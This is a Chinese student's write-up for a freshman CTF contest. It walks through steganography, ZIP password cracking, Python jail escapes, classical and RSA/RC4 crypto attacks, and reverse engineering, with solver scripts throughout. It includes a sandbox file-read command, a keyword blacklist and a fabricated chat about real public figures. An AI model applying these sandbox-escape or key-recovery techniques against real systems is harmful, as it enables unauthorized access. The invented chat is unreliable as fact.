---
title: "ZYCTF 2026 新生赛 WriteUp"
tags:
  - 归档
---

# ZYCTF 2026 新生赛 WriteUp

> **大一新生组** | 队伍名称：**404 not found** | 队员：**suiya111** 
>
> 写了道nc checkin懒得写题解了喵

[TOC]


## <font color="#1E8C6A">misc部分</font>

### **——week1——**

#### >>第一回-首窥未足，更深深处藏魅影；初试奇谋，暗述包裹露真踪

> 附件：风景秀丽的小岛 (1).jpg

使用010editor打开，发现**文件结束标志`FF D9`**的后面有隐藏文字:

```text
 [Jeffrey E.]: The logistics for the weekend are finalized. The G650 is prepped. Are you coming?
[Elon M.]: My schedule is tight with the Starship launch, but I might drop by for the evening session. Is the "entertainment" secured?
[Jeffrey E.]: Everything is arranged as per the elite protocol. 
[Elon M.]: Good. I lost the landing authorization code you sent last time. My assistant wiped the encrypted drive.
[Jeffrey E.]: Don't worry, Elon. Safety first. The new access token for the island's private terminal is: 
"WllQQ3tEM3YxbF9AbTBuZ191NX0=
[Jeffrey E.]: Type it into the terminal at Pier 4. Do not share this with anyone, not even your X engineers.
[Elon M.]: Understood. See you in the shadows.
```

有道翻译一下~

> [杰弗里·E.]：周末的安排已最终确定，G650已准备就绪。你来吗？  
> [埃隆·M.]：我的日程因星舰发射很紧，但晚上可能会顺道过来。娱乐环节已经安排好了吗？  
> [杰弗里·E.]：一切均已按精英协议妥善安排。  
> [埃隆·M.]：很好。上次你发给我的着陆授权码我弄丢了，我的助理清除了加密硬盘。  
> [杰弗里·E.]：别担心，埃隆。安全第一。岛屿私人终端的新访问令牌是：  
> **"WllQQ3tEM3YxbF9AbTBuZ191NX0="** 
> [杰弗里·E.]：在4号码头的终端上输入即可。切勿向任何人透露，包括你的X公司工程师。  
> [埃隆·M.]：明白。暗中见。

将粗体字符串base64解码可得:

```flag
ZYPC{D3v1l_@m0ng_u5}
```

考察知识点：图片结束标志末端隐写

***

#### >>主唱是...?

> 附件：star_night.jpeg

写完这题只能说：

> 前方诡谲莫测时 , 不妨回头看看 , 最krkrdkdk的事物就在那呢

先查看图片的属性>详细信息可以看到：

![image-20260827152457647](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260827152457647.png)

发现不对劲的地方，**分辨率为什么是1080*1020？**原图的分辨率就是这样吗？于是使用**google识图**搜索一二......

找到了有可能的”原图“，打开详细信息如下：

![image-20260827152921416](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260827152921416.png)

**宽高比果然是1：1！**这时候就想到可能通过修改原始图来隐藏图片中的信息。打开010editor，如下：

![image-20260827153541429](C:\Users\Administrator\Desktop\破破烂烂但是不能删\image-20260827153541429.png)

16进制查询`FF C0`(**帧开始**),从此往后的**第4、5个字节`03 FC`代表高**（<font color="#22B14C">这个颜色</font>），随后的**两个字节`04 38`代表宽**（<font color="#00A2E8">这个颜色</font>），验证一下,高：03FC=1020，宽：04 38=1080.

因此我们需要将宽高修改一致，将03FC修改为0438即可~

修改完的图片:

![star_night (6)](C:\Users\Administrator\Desktop\破破烂烂但是不能删\star_night (6).jpeg)

flag即为：

```flag
ZYPC{Zhu_ch@ng_sh1_...?_XingXing!!!}
```

 夺旗成功~

考察知识点：jpeg宽高修改

<font size="2">碎碎念：其实一开始就想到了来着......结果宽高找错地了，于是就绕了好大一圈才绕回来(累)</font>

***

#### >>连环计

> 附件:first_one .zip

压缩包双击打开,发现有一个被加密的压缩包`second_one.zip`，使用**Advanced Archive Password Recovery**暴力破解，得到密码`12345`;打开发现有一个被加密的压缩包`the_last_one.zip`,继续暴力破解得到密码`alan`;打开有一个文件夹`我想了一个5位数字你猜猜是什么`,打开是一个被加密的`flag.jpg`文件,根据线索继续暴力破解,得到密码`46732`,提取文件,打开发现~~被耍了~~没有有用信息,于是使用010editor寻找信息.

![image-20260825202452302](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260825202452302.png)

很明显，这里显示的文件是下部的.png图片,选中`89`一直到尾部,右键>select>save selection保存为新文件,得到`flag_1F593h_2D80h.png`,打开是一个**缺失定位符的二维码**(如下)

![flag_1F593h_2D80h](C:\Users\Administrator\Desktop\破破烂烂但是不能删\flag_1F593h_2D80h.jpg)

> [!important]
>
> 同时也可以使用linux中的**binwalk**查看是否有其他的文件头
>
> 检查到有多个文件可以使用**foremost**分离文件（前提是output文件夹是清空的）

在网络上搜索标准的定位符,进行人工拼接:

![image-20260825203233657](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260825203233657.png)

扫描得到flag：

```flag
ADCTF{Why_Y0u_D0_N0t_tru5t_m3555}（前面是啥我也忘了...zypc?）
```

夺旗成功~

原来想用`QR Research`的,但鉴于我的界面全是:

![image-20260825203619806](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260825203619806.png)

考察知识点:压缩包密码爆破、图片结束标志末端隐写、二维码补全

***

### **——week2——**

#### >>PyJail_01

> ncat连接

![image-20260902210317199](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260902210317199.png)

在**沙箱环境**下有可能受到来自内部的**限制**，但本质上还是python环境，可以尝试不同的指令（如print（）open等等）

这里输入：

```text
open("/flag").read()
```

就得到flag了（恭喜）贴在下面：

```text
zypc{5dcb15fa-6ed2-4633-9cac-ffe85b45bcba}
```

考察知识点：pyjail沙箱

***

#### >>PyJail_02

> ncat连接

进入沙箱,发现这次有黑名单,限制了我们直接读取flag:

```text
BLACKLIST :: open, flag, [, ], import, getattr, _, read
```

但是,通过进入python的调试模式,就可以绕过黑名单:

![image-20260905012600544](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260905012600544.png)

于是flag就是————

```text
zypc{7f488d9a-c7a9-405e-b5da-943f0ec19360}
```

考察知识点：pyjail沙箱绕过

***

#### >>PyJail_03

> ncat连接

(奇怪怎么和上题一样的......)解法同[>>PyJail_02](####>>PyJail_02)

flag就是————

```text
zypc{d6e4ce78-96e2-4155-b577-1684d0cd76a5}
```

考察知识点：pyjail沙箱绕过

***

## <font color="#6345BE">crypto部分</font>

### **——week1——**

#### >>Gaius Julius Caesar

给了密文xwna{aycqP_w0s_ilmuL}并提醒是**凯撒密码**，猜测是右移2位：

```flag
zypc{caesR_y0u_knowN}
```

考察知识点：凯撒密码

<font size="1">凯撒密码那题这头祝一开始想用c写的</font>

```c
#include<stdio.h>
int main(void)
{
	char arr[] = "xwna{aycqP_w0s_ilmuL}";
	char text[30];
	int sz = sizeof(arr) / sizeof(arr[0]);
	int i = 0;
	int num = 2;
	for (num = 1;num < 27;num++)
	{
		for (i = 0;i < sz;i++)
		{
			if (arr[i] >= 'a' && arr[i] <= 'z')
			{
				text[i] = (arr[i] - 'a' + num) % 26 + 'a';
			}
			else if (arr[i] >= 'A' && arr[i] <= 'Z')
			{
				text[i] = (arr[i] - 'A' + num) % 26 + 'A';
			}
			//两个if防止越界
			else
				text[i] = arr[i];
		}
		printf("偏移-%d :%s\n", num,text);
	}
	for (num = 1;num < 27;num++)
	{
		for (i = 0;i < sz;i++)
		{
			if (arr[i] >= 'a' && arr[i] <= 'z')
			{
				text[i] = (arr[i] - 'a' - num) % 26 + 'a';
			}
			else if (arr[i] >= 'A' && arr[i] <= 'Z')
			{
				text[i] = (arr[i] - 'A' - num) % 26 + 'A';
			}
			else
				text[i] = arr[i];
		}
		printf("偏移%d :%s\n", num, text);
	}
	return 0;
}
```

~~（累死了早知道不写了）~~编译结果：

```text
偏移-1 :yxob{bzdrQ_x0t_jmnvM}
偏移-2 :zypc{caesR_y0u_knowN}
偏移-3 :azqd{dbftS_z0v_lopxO}
偏移-4 :bare{ecguT_a0w_mpqyP}
偏移-5 :cbsf{fdhvU_b0x_nqrzQ}
...
```

***

#### >>RSA 入门

> 附件：challenge.py、output.txt

打开`challenge.py`,观察发现是RSA的加密算法.

> RSA是一种非对称加密算法，通过公钥加密、私钥解密实现信息安全，其安全性基于大质数分解的困难性。

首先是**欧拉函数**，φ (n)表示**小于n且与n互质的正整数的个数**。 RSA算法主要通过欧拉函数的两条性质实现：

![image-20260825213837111](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260825213837111.png)

逐行分析`challenge.py`：

```python
from math import gcd

from Crypto.Util.number import bytes_to_long, getPrime

flag = "???"#flag被加密

e = 65537#模反元素，也称为公钥指数，是二进制的1 0000 0000 0000 0001

while True:
    p = getPrime(256)
    q = getPrime(256)#生成两个大质数p、q
    phi = (p - 1) * (q - 1)#计算phi（n）
    if p != q and gcd(e, phi) == 1:#判断：直到p不等于q且e与phi（n）互质
        break

n = p * q
m = bytes_to_long(flag)#m是明文
assert m < n

c = pow(m, e, n)#c为的flag的密文，通过m**e%n得到（模逆运算）

print(f"n = {n}")#泄露了n、p、e、c
print(f"p = {p}")
print(f"e = {e}")
print(f"c = {c}")
```

打开`output.txt`,得到4个重要数据:

```text
n = 9693450965902525203151975176172995681080861147418931903206034534498034123440966808603092936159463154517075171810607667605475979109802020100316370897408891
p = 101680879053867636098808325590839818780874605069657106867336445838589001214999
e = 65537
c = 2235242496034471821658191610095176815854749027927534993177625685535812130324767511938711476969225222153221890076671654140224001601948796684727339099808588
```

c为上文的密文，于是可以编写一个程序来解密得到m（即flag）：

```python
from Crypto.Util.number import *
n = 9693450965902525203151975176172995681080861147418931903206034534498034123440966808603092936159463154517075171810607667605475979109802020100316370897408891
p = 101680879053867636098808325590839818780874605069657106867336445838589001214999
e = 65537
c = 2235242496034471821658191610095176815854749027927534993177625685535812130324767511938711476969225222153221890076671654140224001601948796684727339099808588
q=n//p
phi=(p-1)*(q-1)
d=inverse(e,phi)#模逆元，即pow（e，-1，phi（n））
m=pow(c,d,n)
#print(type(c))
#print(type(b))
#print(type(n))
flag=long_to_bytes(m)#得到的m由大整数转换回字节
print(flag)
```

输出：

```text
zypc{rsa_starts_from_factoring_n}
```

考察知识点：RSA的加密和解密，python编程能力

参考:[RSA算法原理详解（简单易懂）_rsa加密算法详解-CSDN博客](https://blog.csdn.net/qq_36665989/article/details/123184780)、[非对称加密算法--RSA加密原理详解-CSDN博客](https://blog.csdn.net/wjiabin/article/details/85228078?spm=1001.2101.3001.6650.5&utm_medium=distribute.pc_relevant.none-task-blog-2~default~BlogCommendFromBaidu~Rate-5.pc_relevant_antiscan&depth_1-utm_source=distribute.pc_relevant.none-task-blog-2~default~BlogCommendFromBaidu~Rate-5.pc_relevant_antiscan&utm_relevant_index=10)

附上：[RSA算法补充](# RSA算法)

***

#### >>Vigenère

题目给了两个信息：

**YWEe{1_RCT_xHEtpDPt}**（密文）和**keyke : \x7a \x79 \x70 \x63 \x7a \x79**（密钥密。？）

通过百度得到这是**Vigenère密码**，而keyke也就是解密的密钥：**zypczy**（fromhex），但其实真正的密钥key是**zypc**！然后去网上找个线上解密工具可得到：

```flag
ZYPc{1_SEE_vIGenERe}（开头是啥忘了）
```

考察知识点:Vigenère密码

下题下题~

***

#### >>XOR 入门

> 附件含challenge.py,ciphertext.txt

xor即按位异或，同则为0，不同为1。

xor加密的原理有二：1）a^a=0 ; 2)a^0=0

两者结合可以实现在拥有密钥c的情况下对明文b进行加密（a^b=c,c^a=b,a即为密文）

而解密就是上述的**反向运算**！

打开challerge.py:

```python
key = b"114514"
flag = b"???"

ciphertext = bytes(
    value ^ key[i % len(key)]#密文重复
    for i, value in enumerate(flag)
)

print(f"ciphertext = {ciphertext.hex()}")
```

解密只需要在原来的基础上稍作修改：

```python
cypher = bytes.fromhex('4b4844564a4c01436b5c426b425e6b705047484c')
key = b"114514"
ciphertext = bytes(
    value ^ key[i % len(key)]
    for i, value in enumerate(cypher)
)
print(ciphertext)
```

得到flag~

```flag
zypc{x0r_is_so_Easy}
```

考察知识点：XOR加密

链接~[Python制作CTF工具：异或解密 - suiya111 - 博客园](https://www.cnblogs.com/suiya111/p/22600980)

***

#### >>巴别塔圣歌

>  附件含：01.png,02.png,03.png,flag.png

通过前三个图片中的信息映射得到flag的明文：

```text
zypc{i_see_you_mean}
```

考察知识点：字母映射

***

#### >>黄道十二宫

> 附件：杀手的留言.txt

在文本文档里面看不清楚，处理成表格：

| 行   | 字符1 | 字符2 | 字符3 | 字符4 | 字符5 |
| :--- | :---- | :---- | :---- | :---- | :---- |
| 1    | O     | _     | t     | _     | p     |
| 2    | b     | c     | n     | o     | c     |
| 3    | n     | h     | e     | {     | l     |
| 4    | z     | y     | e     | m     | _     |
| 5    | e     | d     | o     | a     | _     |
| 6    | g     | d     | a     | e     | d     |
| 7    | c     | i     | e     | a     | n     |
| 8    | y     | d     | i     | a     | n     |
| 9    | c     | i     | _     | o     | p     |
| 10   | b     | h     | _     | u     | i     |
| 11   | s     | t     | t     | e     | k     |
| 12   | r     | i     | c     | _     | a     |
| 13   | w     | i     | e     | l     | a     |
| 14   | l     | n     | i     | n     | d     |
| 15   | z     | !     | e     | c     | l     |
| 16   | a     | l     | y     | }     | r     |

然后乖乖的按照要求进行读取，有两点注意：1）很明显开头应该是zypc，从15行1列z开始，也验证了这一点；2）如果处理时溢出就在改行循环

得到flag：

```flag
zypc{zodiac_killer_one_day_it_will_be_deciphered!}
```


---

### **——week2——**

#### >>ez_xor

> 附件：challenge.py,output.py

居然还有xor重制版，打开发现是用一个不知道的key（范围：1-256）进行正常的xor操作。

直接暴力解决，遍历所有的key并将结果打印，于是：

```py
flag= b'zypc'
flag_hex=bytes.fromhex("20232a392122352805332905332e2905352d340533342c3f28293f27")
for i in range(256):
    text=bytes(i^value for value in flag_hex)
    print(f"this is : {i,text}")
```

运行：

```text
...
this is : (75, b'kharji~cNxbNxebN~f\x7fNx\x7fgtcbtl')
this is : (76, b'lofumnydI\x7feI\x7fbeIyaxI\x7fx`sdesk')
this is : (77, b'mngtloxeH~dH~cdHx`yH~yaredrj')
this is : (78, b'nmdwol{fK}gK}`gK{czK}zbqfgqi')
this is : (79, b'olevnmzgJ|fJ|afJzb{J|{cpgfph')
this is : (80, b'psziqrexUcyUc~yUe}dUcd|oxyow')
this is : (81, b'qr{hpsdyTbxTb\x7fxTd|eTbe}nyxnv')
this is : (82, b'rqxkspgzWa{Wa|{Wg\x7ffWaf~mz{mu')
this is : (83, b'spyjrqf{V`zV`}zVf~gV`g\x7fl{zlt')
this is : (84, b'tw~muva|Qg}Qgz}Qay`Qg`xk|}ks')
this is : (85, b'uv\x7fltw`}Pf|Pf{|P`xaPfayj}|jr')
this is : (86, b'vu|owtc~Se\x7fSex\x7fSc{bSebzi~\x7fiq')
this is : (87, b'wt}nvub\x7fRd~Rdy~RbzcRdc{h\x7f~hp')
this is : (88, b'x{rayzmp]kq]kvq]mul]kltgpqg\x7f')
this is : (89, b'yzs`x{lq\\jp\\jwp\\ltm\\jmufqpf~')
this is : (90, b'zypc{xor_is_its_own_inverse}')<-这里这里
...
```

于是flag就是————！

```text
zypc{xor_is_its_own_inverse}
```

考察知识点：xor操作符

---

#### >>X-box

> 附件：challenge.py,ciphertext.txt

考完了非对称加密，这里给出了一个对称加密的算法：**s盒**

![image-20260902230859434](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260902230859434.png)

综合给出的.py文件，分析一下加密逻辑：

首先通过`ramdom.seed()`放入种子,这种子会决定之后随机的方向,理论上只要种子相同,之后的随机操作也会不同,即`random.shuffle()`函数打乱之后生成的数组也会不同.

据此可以遍历简单的种子,根据已知的`zypc{`密文,尝试是否能够命中:

```py
import random

def generate_x_box(num):
    random.seed(num)
    sbox = list(range(256))
    random.shuffle(sbox)
    return sbox

def find(table, byte):
    row = (byte >> 4) & 0x0F
    col = byte & 0x0F
    val = table[row * 16 + col]
    return val

n = "zypc{"

if __name__ == "__main__":
    for num in range(256):
        xbox = generate_x_box(num)
        flag = []
        for i in n:
            a = find(xbox,(ord(i)))
            flag.append(str(a))
        print(str(num) + '：' + ' '.join(flag))
```

输出:

```text
...
8：10 202 221 2 197
9：145 39 99 82 104
10：181 21 74 104 236<-这里这里
11：82 180 78 76 129
12：225 46 161 69 118
...
```

确定:**seed=10**

之后是根据种子生成一个字典,将剩下的密文**爆出来**	

```py
import random

def generate_x_box(num):
    random.seed(num)
    sbox = list(range(256))
    random.shuffle(sbox)
    return sbox

def find(table, byte):
    row = (byte >> 4) & 0x0F
    col = byte & 0x0F
    val = table[row * 16 + col]
    return val

n = "abcdefghijklmnopqrstuvwxyz1234567890_{}ABCDEFGHIJKLMNOPQRSTUVWHYZ"

if __name__ == "__main__":
    xbox = generate_x_box(10)
    flag = []
    for i in n:
        a = find(xbox,(ord(i)))
        flag.append(str(a))
    print(' '.join(flag))
```

输出:

```text
146 161 104 0 4 117 12 56 245 121 162 192 203 152 148 74 180 53 17 51 178 59 86 219 21 181 225 226 23 182 75 79 10 176 250 132 143 236 187 223 31 119 37 14 251 239 25 101 242 217 200 78 129 189 54 87 33 43 142 64 55 228 25 108 58
```

然后flag就手操出来了...

```text
zypc{you_know_the_sbox}
```

<font size="2">(后面可能会在结尾附上聪明一点的方法)</font>

考察知识点:sbox加密

#### >>RC FOUR

>附件：challenge.py,ciphertexts.py
>
>希望你能理解rc4的本质和流密码

附上challenge.py的源码：

```py
from secrets import token_bytes
# Keystream
def rc4_init(key):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    return S
# PRGA
def rc4_crypt(key, data):
    S = rc4_init(key)
    i = 0
    j = 0
    out = []
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        keystream_byte = S[(S[i] + S[j]) % 256]
        out.append(byte ^ keystream_byte)
    return bytes(out)


KEY = token_bytes(16)
WELCOME_MSG = b"zypc{welcome_to_the_crypto_challenge_2026}"
FLAG = b"???"

print(f"ciphertext: '{rc4_crypt(KEY, WELCOME_MSG).hex()}'")
print(f"flag: '{rc4_crypt(KEY, FLAG).hex()}'")
```

大体流程分为两个：`# Keystream`部分**初始化s盒**，以及`# PRGA`部分获得**密钥流**。每完成一次加密,就会打乱一次s盒,以实现较强的**伪随机**.

在`ciphertext.py`中给出了**加密过的**ciphertext和flag,而ciphertext则应该是`WELCOME_MSG`的密文,就可以实现在密钥`key`未知的情况下<font color="red">直接推出密钥流</font>,这利用到了异或加密的特性,即**自反性**和**可逆性**,于是可以写出以下解密代码:

```py
WELCOME_MSG = b"zypc{welcome_to_the_crypto_challenge_2026}"
ciphertext= bytes.fromhex("653852b03ac7e29ba6670274fc192b26d7d66ce5c424d70d01bf9155847521eaccb8efbe492682bac593")
flag=bytes.fromhex("653852b03ac2e4c39a630a68fc012118c8cd56cacb37c71301b5b64291")

keystream_byte=[]
zypc=[]
for a,b in zip(WELCOME_MSG,ciphertext):
    keystream_byte.append(a^b)#重新得到密钥流
for c,d in zip(flag,keystream_byte):
    zypc.append(chr(c^d))
print("".join(zypc))
```

运行得到flag就是————

```text
zypc{rc4_key_leaks_plaintext}
```

考察知识点：RC4加密解密，按位异或的特性

---

### **——week3——**

#### >>签个名呗

> 题目提供ncat入口

一个签名入口，提供了RSA加密的n和e，以及目标target。题目的目的是将target解密得到的明文输入，**但不允许直接签名target本身。**

这就需要运用模运算的性质。令签名后的target为sign(target),于是：
$$
sign(target)=target^dmodn
$$
同时：
$$
target=（target\div2）\times2
$$
于是得到：
$$
sign(target)=(sign(target/2)\times sign(2))modn
$$
进入环境，得到对应的sign(target/2)和sign(2)：

```text
target=72619266107927674218766397382382141030342359902218338049260345639203963178578

n=49297861308696353195328991084652751995982708646695255866707910528399471892933066494225153815287890150595451064375347415248424754124196012269289802105955637284267625576035340093989579693316864508483549368671639243756560945186755595463336978924562133838952761956061580105766504382437029533048836879795072680501

target/2=36309633053963837109383198691191070515171179951109169024630172819601981589289

签名：
sign(target/2)=7972953005591287769640083062617665040837034003082372788434596303779531954271734763518248579735886837383801031221186789867802758235979026236523672938379207973911353976949761929076796166846319771449479929288211960676703579786111934900321193753885610641163048487565752730853203281607203037657208980052517675128

sign(2)=41402934886536650673263745501067142397076806293556949512005011239162622370434171599739733878610450432677438240241150859811860496293503871540399698478396620001657851766388420023494150063502323360568796481049597954791656250274724172623549183219395071307831023880252088316237014540504042074076067797408243741917

sign(target/2)*sign(2)=330103654143912772053647294527149119113078943582106507449148132277660176431795179552139895456742332444286292682736747249270259695664501648638515919289232029643737831650918471846294617058917675839563935710443007976515402560946950536738139391224400704285675631295951360314303130559978093234797666721125264580656421935243124679283600667225282079528255369607007976674894830679004054544899904479632106354576234922205224284232775784850718813700786643271576159135012971090970467511183218511928869875098487433373406274209325434848873007443848068946171131323855818110281010901412610532908397167935354489643479887036081940376
```

然后将`sign(target/2)*sign(2)`模一个2:

```python
sign1=//这是sign(target/2)*sign(2)的值
target=sign1%n
print(target)
```

输出:

```text
9484379631631826114361156252412746134248582391227083217057189169206645426735128300501483686977803379898300995406631258293551229713337715683682929253030769235101959899521369775167589929924609689662896224260012060075285446345584404070127573790849774872783968710791634516927007071932402127575929884631477839576
```

然后提交,得到flag:

```text
zypc{fcd612de-4d6d-4e23-a41a-a407dd04eff7}
```

考察知识点:rsa加密原理,模运算乘法的性质

---

#### >>COPPER!!!

> 附件：task.py
>
> Coppersmith是一种用来求解多项式方程小根的方法

题目的task.py如下：

```py
from Crypto.Util.number import bytes_to_long, getPrime
from secret import flag


m = bytes_to_long(flag)

p = getPrime(512)
q = getPrime(512)
n = p * q
e = 65537
c = pow(m, e, n)

print(f"n = {n}")
print(f"c = {c}")
print(f"gift = {p >> 242 << 242}")

# n = 140327665931428241706507247511826886093740217602461830887409831500907969733799184229464348140160717878309720399630609215454541244678351056811787417196168382507927421098335348193151253309598658732867196073226290597125288893904368001961122132820607200984760479764946667413007554875074320153039722778153742311461
# c = 74995704456616820719100690057322421247346194574347593684166139608717332377476192115661760565358462457408691247204954542529153656305113007784985375119964290114236210309445462433459829367216332501983787074197719310702291526862513283453963097700207339607157037260835500137765970074635321455786959911253844517767
# gift = 10624933113294618279573202784441760013655396375905613681685286099208112761702666800205202039706203159304470097907734264202015597857475766737342007968006144

```

看似是正常的RSA，但是n的因子p却缺失了它的低242位：左移丢失242位，右移使得原来的242位**全部变成了0**。因此可以得到：
$$
p=gift+x
$$
p是n的一个**根**，于是我们的目的就是根据已知的n和有关p的表达式，计算出一些**大概**的p，再验证他们是否是真的p（n%p\==0）。这就是Coppersmith算法，在sagemath官方网页中是这么说的：

> Let **N** be the characteristic of the base ring this polynomial is defined over. This method returns small roots of this polynomial **modulo some factor b of N**, with the constraint that **b ≥ N^beta**.

翻译过来就是：

>**设 N 是这个多项式所定义的基础环的特征。此方法返回该多项式在 N 的某个因子 b 模下的小根，约束条件是 b ≥ N^beta。**

只要我们给`p=gift+x`上几层**约束**，类似与前面的[>>py打包与z3约束求解](####>>py打包与z3约束求解)。

基于多项式`f=gift+x`是有**肯定**一个较小的根的,我们可以使用sage中的`small_roots()`工具来求解,依据现在已知的信息可以得到:

- 作为多项式的根,x是**小于**`2^242`的
- 作为n的一个因子,p是在`n^0.5`附近的

于是代码部分就像这样:

```py
roots = f.small_roots(X=2^kbits, beta=beta, epsilon=eps)
```

`kbits`的值为242,表示这个根x最大不会超过`2^kbits`;`beta`表示这个p的占比,占n的`^beta`,比如`beta=0.5`代表**至少p的大小是n开二次方**。而`epsilon`代表`small_roots()`在计算时的精度,这个值越小,计算的越精确,至少在`0.03`左右.

避免由于模糊的约束导致的反复修改,我们可以使用嵌套for循环,在不同的beta和epsilon下计算,即:

```py
for beta in [0.49, 0.48, 0.45, 0.40]:
    for eps in [0.05, 0.03, 0.02, 0.01]:
        roots = f.small_roots(X=2^kbits, beta=beta, epsilon=eps)
```

然后是构建计算的**环境**,先创建一个**多项式环(PolynomialRing)**:

```py
PR.<x> = PolynomialRing(Zmod(n))
```

目的是搭建一个**模n**的环境,以及定义一个未知数`x`。

接下来是定义f，他是由一个同余式转化而来的，即：
$$
p=gift+x\equiv0mod(p)
$$
因为gift+x就等于p,所以显然成立。

最后是判断和输出。判断这个p是否为我们要的p（n%p\==0?）,找到了就输出p。

代码如下~

```py
from sage.all import *

n = 140327665931428241706507247511826886093740217602461830887409831500907969733799184229464348140160717878309720399630609215454541244678351056811787417196168382507927421098335348193151253309598658732867196073226290597125288893904368001961122132820607200984760479764946667413007554875074320153039722778153742311461
gift = 10624933113294618279573202784441760013655396375905613681685286099208112761702666800205202039706203159304470097907734264202015597857475766737342007968006144

kbits = 242
PR.<x> = PolynomialRing(Zmod(n))
f = gift + x

for beta in [0.49, 0.48, 0.45, 0.40]:
    for eps in [0.05, 0.03, 0.02, 0.01]:
        roots = f.small_roots(X=2^kbits, beta=beta, epsilon=eps)
        for r in roots:
            p = gift + int(r)
            if n % p == 0:
                print("找到啦啦啦")
                print("p =", p)
                exit()
```

在Ubantu中运行，如下：

打开wsl，先打开sage环境：

```bash
conda activate sage
```

然后创建一个文件`coppersmith.sage`:

```text
nano coppersmith.sage
```

装载代码:

![image-20260909225922544](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260909225922544.png)

保存`ctrl+o`并退出`ctrl+x`。最后运行：

![image-20260909230108580](C:\Users\Administrator\Desktop\笔记 博客\ctf\assets\image-20260909230108580.png)

复制得到p，然后构建RSA解密代码：

```py
from Crypto.Util.number import *

p = 10624933113294618279573202784441760013655396375905613681685286099208112761702666801084343501445714705216666250703631737589111572637879517939548910827418867
n = 140327665931428241706507247511826886093740217602461830887409831500907969733799184229464348140160717878309720399630609215454541244678351056811787417196168382507927421098335348193151253309598658732867196073226290597125288893904368001961122132820607200984760479764946667413007554875074320153039722778153742311461
e = 65537
c = 74995704456616820719100690057322421247346194574347593684166139608717332377476192115661760565358462457408691247204954542529153656305113007784985375119964290114236210309445462433459829367216332501983787074197719310702291526862513283453963097700207339607157037260835500137765970074635321455786959911253844517767

q = n//p
phi_n=(p-1)*(q-1)
d=pow(e,-1,phi_n)
m=pow(c,d,n)
print(f'flag就是————{long_to_bytes(m)}')
```

输出flag~

```text
zypc{c0pp3r_4nd_mu1t1pl3_pr0gr3ss1ng}
```

考察知识点：sage，RSA解密，factoring-with-high-bits-known

参考：[sagemath_同余运算总结_sage zmod-CSDN博客](https://blog.csdn.net/qq_51999772/article/details/122045282)[Coppersmith 相关攻击 - CTF Wiki](https://ctf-wiki.org/crypto/asymmetric/rsa/rsa_coppersmith_attack/#factoring-with-high-bits-known)中的Factoring with High Bits Known一节 , https://doc.sagemath.org/html/en/reference/polynomial_rings/sage/rings/polynomial/polynomial_modn_dense_ntl.html#sage.rings.polynomial.polynomial_modn_dense_ntl.small_roots,

---

## <font color="#DE8E1E">reserve部分</font>

### **——week1——**

#### >>第二回 机巧神工，f5一键开混沌；奇兵天降, 千里索迹定乾坤

> 附件：IDA.exe

**跟着指令走就行了。**

打开ida，打开文件，得到第一部分`ZYPC{Th3_`;双击`tap_me`,跳转到函数,得到第二部分`m05t_`;然后找到函数`_sub_1337`得到第三部分`1mp0rt_`;然后按G跳转到`final_secret`,得到最后一部分`"t00l}`

拼接起来得到:

```text
ZYPC{Th3_m05t_1mp0rt_t00l}
```

考察知识点:ida基础

---

#### >>第三回-移花接木，诡谲密码迷人眼；顺藤摸瓜，魔改密码现原形

> 附件:B4se_64.exe

一打开就问密码，我不到啊。

使用ida打开，快捷键`shift+f12`查找所有字符串,找到两串可疑的数据:

```text
vWWjjZPy3rcJdHyAbLjHbKwpzWMCdic6mHwJolt8obJq
qwertyuiopasdfghjklzxcvbnm1234567890QWERTYUIOPASDFGHJKLZXCVBNM@#
```

第一行应该是密文(你说得对),而第二行根据提示,这是**魔改版base64**的**映射表**!下面是基础base64的解码基础:

密文根据映射表(A-0,B-1...)得到一串两位整数,映射表一般为64个(0-63),然后将整数转换为六位二进制,再拆分为8位二进制,再按照ASCII码转换为明文.

于是可以写成这样的程序~

```python
#通过模仿base64的方法实现魔改base64的解码（认真）很明显有ds的参与...
def base64_mo(s):
    idx="qwertyuiopasdfghjklzxcvbnm1234567890QWERTYUIOPASDFGHJKLZXCVBNM@#"#映射表
    char_to_idx={c:i for i,c in enumerate(idx)}#将索引与映射表中元素一一对应（i和c）
    binary_1=""
    for char in s:
        index = char_to_idx[char]
        binary_1+=format(index,'06b')#得到6位二进制，并拼接在binary_1的最后面
    result=bytearray()#bytearray 是什么？是一个可变的字节序列每个元素是 0-255 的整数可以像列表一样添加元素
    for i in range(0,len(binary_1),8):#跳着走；步长为8
        byte_bits=binary_1[i:i+8]
        if len(byte_bits)<8:#防止最后二进制位数小于8
            break
        byte_value=int(byte_bits,2)
        result.append(byte_value)#将解密出的两位整数放进result中
    return bytes(result)
print(base64_mo("vWWjjZPy3rcJdHyAbLjHbKwpzWMCdic6mHwJolt8obJq"))#调用函数，大功告成！
```

输出得到flag：

```text
ZYPC{Ep5t31n_d3_PIN_y0u_g0t!!!!}
```

考察知识点：ida信息查找，base64拓展

>[!note]
>
>这题真的很棒啊 对于base64还是半吊子的w来说 赞美一下~

---

#### >>第四回-拔地飞梭，无人机巧越禁地；九曲回廊，迷宫深处斩乱麻

> 附件：The_Ma2e.exe

双击打开，问我路怎么走。也许是什么迷宫吗。？

使用ida打开，按`f5`查看伪代码，发现是一类maze题目。这时候需要找到迷宫的“样子”，再得到相应的步骤。

~~在一通瞎点下~~发现`data_start`比较可疑，双击可以发现它又指向一个地址`a01111111000100`,顺着过去可以找到：

```text
0111111100010001110101011001010110111101100000011111110111111151
```

处理一下~

```text
01111111
00010001
11010101
10010101
10111101
10000001
11111101
11111151
```

其中1是墙壁，0是可通过道路，5就是终点！

得到路径，并转化为键盘上的wasd：

```text
sddssassdddddss
```

由于这exe一打开就闪退，使用win自带的cmd打开并使用cd跳转到对应路径,输入得到flag~

```flag
ZYPC{sddssassdddddss}
```

